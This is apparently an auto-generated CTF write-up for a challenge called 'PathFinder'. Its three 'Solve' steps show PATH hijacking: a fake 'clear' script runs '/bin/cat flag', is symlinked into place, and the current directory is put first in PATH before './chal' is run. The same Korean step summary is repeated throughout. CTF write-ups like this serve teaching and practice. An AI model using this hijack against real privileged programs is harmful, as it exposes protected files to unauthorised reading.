# PathFinder

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-9A89BFB08032CD06`
> Repository: korkeep/CTF
> Original path: level1/PathFinder/readme.md
> Source: https://github.com/korkeep/CTF/blob/14176fddd26a19c2e6e1df0c6d245e02762b2aef/level1/PathFinder/readme.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** CTF
**Difficulty:** 

## Description

1. 가짜 clear를 만듦 2. 심볼릭 링크를 만든다 (ln -s 이용) 3. 현재 디렉토리를 PATH의 최우선으로 설정

## Concept

1. 가짜 clear를 만듦 2. 심볼릭 링크를 만든다 (ln -s 이용) 3. 현재 디렉토리를 PATH의 최우선으로 설정

## Objective

Reproduce the documented solution for PathFinder and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Solve
- Solve (command 2)
- Solve (command 3)

## Phases

### exploitation: Solve

1. 가짜 clear를 만듦 2. 심볼릭 링크를 만든다 (ln -s 이용) 3. 현재 디렉토리를 PATH의 최우선으로 설정

```bash
echo '/bin/cat flag' > fake
chmod +x fake
```

### exploitation: Solve (command 2)

1. 가짜 clear를 만듦 2. 심볼릭 링크를 만든다 (ln -s 이용) 3. 현재 디렉토리를 PATH의 최우선으로 설정

```bash
ln -s ./fake clear
```

### exploitation: Solve (command 3)

1. 가짜 clear를 만듦 2. 심볼릭 링크를 만든다 (ln -s 이용) 3. 현재 디렉토리를 PATH의 최우선으로 설정

```bash
export PATH=./:$PATH
./chal
```

## Source

- Repository: `korkeep/CTF`
- Path: `level1/PathFinder/readme.md`
- Commit: `14176fddd26a19c2e6e1df0c6d245e02762b2aef`
- URL: https://github.com/korkeep/CTF/blob/14176fddd26a19c2e6e1df0c6d245e02762b2aef/level1/PathFinder/readme.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
